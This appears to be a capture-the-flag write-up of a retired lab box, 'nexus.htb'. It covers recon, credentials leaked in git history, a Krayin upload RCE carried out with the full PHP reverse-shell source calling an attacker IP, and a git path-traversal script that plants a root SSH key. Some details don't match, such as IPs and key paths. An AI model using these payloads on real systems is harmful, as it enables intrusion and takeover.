# Box: <name>
- Retired: yes
- OS: Linux
- Target IP: 10.129.42.89
- Attacker IP: 10.10.14.129
- Date tested: 29 December 2026

## Recon
$nmap 10.129.42.89
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-20 14:48 +0700
Nmap scan report for 10.129.42.89
Host is up (0.015s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

Nmap done: 1 IP address (1 host up) scanned in 3.18 seconds

There is a port 80 which is a webpage I can open
Website : /home/ChromeHearts/nexus.png
nothing much on the website other than a hiring manager's email

before I can fuzz the site, I have to run
$echo 10.129.42.89 nexus.htb | sudo tee -a /etc/hosts

using ffuf I managed to found 2 subdomains
$ffuf -w ~/Downloads/wordlist/bitquark-subdomains-top100000.txt:FFUZ -u http://nexus.htb/ -H "Host: FFUZ.nexus.htb" -fw 4
v2.1.0-dev

:: Method           : GET
:: URL              : http://nexus.htb/
:: Wordlist         : FFUZ: /home/ChromeHearts/Downloads/wordlist/bitquark-subdomains-top100000.txt
:: Header           : Host: FFUZ.nexus.htb
:: Follow redirects : false
:: Calibration      : false
:: Timeout          : 10
:: Threads          : 40
:: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
:: Filter           : Response words: 4

git      [Status: 200, Size: 14472, Words: 1195, Lines: 242, Duration: 28ms]
billing  [Status: 302, Size: 390, Words: 60, Lines: 12, Duration: 1159ms]

git.nexus.htb : /home/ChromeHearts/gitea.png
There is already a git project there
Opening that project, we can see a .env file with nothing too important
But if I look at the commit history, I found a .env file with
DB_DATABASE=krayin
DB_USERNAME=krayin
DB_PASSWORD=N27xh!!2ucY04

## Foothold
Using the hiring manager's email from the website and DB_PASSWORD, we can login to billing.nexus.htb
There, we found that billing.nexus.htb is running krayin version 2.2.0 which is vulnerable to CVE-2026-5370 which lets us execute code remotely

There I uploaded a php reverse shell, then I monitor where that email is saved to using burpsuite.
Saved Destination : http://billing.nexus.htb/storage/emails/1/php-reverse-shell.php
Payload : 
<?php
// php-reverse-shell - A Reverse Shell implementation in PHP
// Copyright (C) 2007 pentestmonkey@pentestmonkey.net
//
// This tool may be used for legal purposes only.  Users take full responsibility
// for any actions performed using this tool.  The author accepts no liability
// for damage caused by this tool.  If these terms are not acceptable to you, then
// do not use this tool.
//
// In all other respects the GPL version 2 applies:
//
// This program is free software; you can redistribute it and/or modify
// it under the terms of the GNU General Public License version 2 as
// published by the Free Software Foundation.
//
// This program is distributed in the hope that it will be useful,
// but WITHOUT ANY WARRANTY; without even the implied warranty of
// MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
// GNU General Public License for more details.
//
// You should have received a copy of the GNU General Public License along
// with this program; if not, write to the Free Software Foundation, Inc.,
// 51 Franklin Street, Fifth Floor, Boston, MA 02110-1301 USA.
//
// This tool may be used for legal purposes only.  Users take full responsibility
// for any actions performed using this tool.  If these terms are not acceptable to
// you, then do not use this tool.
//
// You are encouraged to send comments, improvements or suggestions to
// me at pentestmonkey@pentestmonkey.net
//
// Description
// -----------
// This script will make an outbound TCP connection to a hardcoded IP and port.
// The recipient will be given a shell running as the current user (apache normally).
//
// Limitations
// -----------
// proc_open and stream_set_blocking require PHP version 4.3+, or 5+
// Use of stream_select() on file descriptors returned by proc_open() will fail and return FALSE under Windows.
// Some compile-time options are needed for daemonisation (like pcntl, posix).  These are rarely available.
//
// Usage
// -----
// See http://pentestmonkey.net/tools/php-reverse-shell if you get stuck.

set_time_limit (0);
$VERSION = "1.0";
$ip = '10.10.15.117';  // CHANGE THIS
$port = 4455;       // CHANGE THIS
$chunk_size = 1400;
$write_a = null;
$error_a = null;
$shell = 'uname -a; w; id; /bin/sh -i';
$daemon = 0;
$debug = 0;

//
// Daemonise ourself if possible to avoid zombies later
//

// pcntl_fork is hardly ever available, but will allow us to daemonise
// our php process and avoid zombies.  Worth a try...
if (function_exists('pcntl_fork')) {
	// Fork and have the parent process exit
	$pid = pcntl_fork();
	
	if ($pid == -1) {
		printit("ERROR: Can't fork");
		exit(1);
	}
	
	if ($pid) {
		exit(0);  // Parent exits
	}

	// Make the current process a session leader
	// Will only succeed if we forked
	if (posix_setsid() == -1) {
		printit("Error: Can't setsid()");
		exit(1);
	}

	$daemon = 1;
} else {
	printit("WARNING: Failed to daemonise.  This is quite common and not fatal.");
}

// Change to a safe directory
chdir("/");

// Remove any umask we inherited
umask(0);

//
// Do the reverse shell...
//

// Open reverse connection
$sock = fsockopen($ip, $port, $errno, $errstr, 30);
if (!$sock) {
	printit("$errstr ($errno)");
	exit(1);
}

// Spawn shell process
$descriptorspec = array(
   0 => array("pipe", "r"),  // stdin is a pipe that the child will read from
   1 => array("pipe", "w"),  // stdout is a pipe that the child will write to
   2 => array("pipe", "w")   // stderr is a pipe that the child will write to
);

$process = proc_open($shell, $descriptorspec, $pipes);

if (!is_resource($process)) {
	printit("ERROR: Can't spawn shell");
	exit(1);
}

// Set everything to non-blocking
// Reason: Occsionally reads will block, even though stream_select tells us they won't
stream_set_blocking($pipes[0], 0);
stream_set_blocking($pipes[1], 0);
stream_set_blocking($pipes[2], 0);
stream_set_blocking($sock, 0);

printit("Successfully opened reverse shell to $ip:$port");

while (1) {
	// Check for end of TCP connection
	if (feof($sock)) {
		printit("ERROR: Shell connection terminated");
		break;
	}

	// Check for end of STDOUT
	if (feof($pipes[1])) {
		printit("ERROR: Shell process terminated");
		break;
	}

	// Wait until a command is end down $sock, or some
	// command output is available on STDOUT or STDERR
	$read_a = array($sock, $pipes[1], $pipes[2]);
	$num_changed_sockets = stream_select($read_a, $write_a, $error_a, null);

	// If we can read from the TCP socket, send
	// data to process's STDIN
	if (in_array($sock, $read_a)) {
		if ($debug) printit("SOCK READ");
		$input = fread($sock, $chunk_size);
		if ($debug) printit("SOCK: $input");
		fwrite($pipes[0], $input);
	}

	// If we can read from the process's STDOUT
	// send data down tcp connection
	if (in_array($pipes[1], $read_a)) {
		if ($debug) printit("STDOUT READ");
		$input = fread($pipes[1], $chunk_size);
		if ($debug) printit("STDOUT: $input");
		fwrite($sock, $input);
	}

	// If we can read from the process's STDERR
	// send data down tcp connection
	if (in_array($pipes[2], $read_a)) {
		if ($debug) printit("STDERR READ");
		$input = fread($pipes[2], $chunk_size);
		if ($debug) printit("STDERR: $input");
		fwrite($sock, $input);
	}
}

fclose($sock);
fclose($pipes[0]);
fclose($pipes[1]);
fclose($pipes[2]);
proc_close($process);

// Like print, but does nothing if we've daemonised ourself
// (I can't figure out how to redirect STDOUT like a proper daemon)
function printit ($string) {
	if (!$daemon) {
		print "$string\n";
	}
}

?> 

If I set up a listener
$nc -lvnp 4455
Then open http://billing.nexus.htb/storage/emails/1/php-reverse-shell.php, I got reverse shell. Then to actually start a shell
$script -qc /bin/bash /dev/null

There I found another .env file (~/var/www/krayin/.env), There is a different DB_PASSWORD (y27xb3ha!!74GbR)

There is also a folder named jones in /home

$ssh jones@10.129.42.89 
and use the new DB_PASSWORD to login into ssh and find the user flag
## Privilege escalation
Using
$systemctl list-timers
we can find that the system triggers a sync every 2 minutes

The script that does that by
target = os.path.join(stage_path, filepath) 
os.makedirs(os.path.dirname(target), exist_ok=True) 
This lets us write anything into the git file

Clone the git into a new gitea repo
Go to /tmp and make a new ssh key : $ssh-keygen -t ed25519 -f /tmp/.k -N ''

Back to my own kali machine, I copied the following payload and transfer it to the target using python -m http.server and wget
Payload : 
#!/usr/bin/env python3
import hashlib,zlib,os,subprocess,sys,time

def write_obj(data,t):
    h=("%s %d"%(t,len(data))).encode()+b"\x00"
    s=h+data
    sha=hashlib.sha1(s).hexdigest()
    d=os.path.join(".git","objects",sha[:2])
    os.makedirs(d,exist_ok=True)
    p=os.path.join(d,sha[2:])
    if not os.path.exists(p):
        open(p,"wb").write(zlib.compress(s))
    return sha

def entry(mode,name,sha):
    return("%s %s"%(mode,name)).encode()+b"\x00"+bytes.fromhex(sha)

if not os.path.isdir(".git"):
    print("Run inside git repo");sys.exit(1)

r=subprocess.run(["cat","/tmp/mykey.pub"],capture_output=True,text=True)
if r.returncode!=0:
    print("ssh-keygen -f /tmp/mykey -N ''");sys.exit(1)
key=r.stdout.strip()+"\n"

blob=write_obj(key.encode(),"blob")
readme=write_obj(b"# Template\n","blob")
ssh_t=write_obj(entry("100644","authorized_keys",blob),"tree")
cur=write_obj(entry("40000",".ssh",ssh_t),"tree")
fir=write_obj(entry("40000","root",cur),"tree")
for i in range(4):
    fir=write_obj(entry("40000","..",fir),"tree")
root=write_obj(entry("100644","README.md",readme)+entry("40000","..",fir),"tree")
ts=int(time.time())
c="tree %s\nauthor x <x@x> %d +0000\ncommitter x <x@x> %d +0000\n\ninit\n"%(root,ts,ts)
sha=write_obj(c.encode(),"commit")
os.makedirs(os.path.join(".git","refs","heads"),exist_ok=True)
open(os.path.join(".git","refs","heads","main"),"w").write(sha+"\n")
print("Done: "+sha)

back at the ssh shell, I ran the payload then push the new repo into main
At the gitea page, a new directory that contains an ssh key has been created

use that key to login to root via ssh
$ssh root@nexus.htb

$cat root.txt to find the root flag

## Screenshots
/home/ChromeHearts/nexus.png
/home/ChromeHearts/gitea.png

## Other observations
CVE-2026-5370
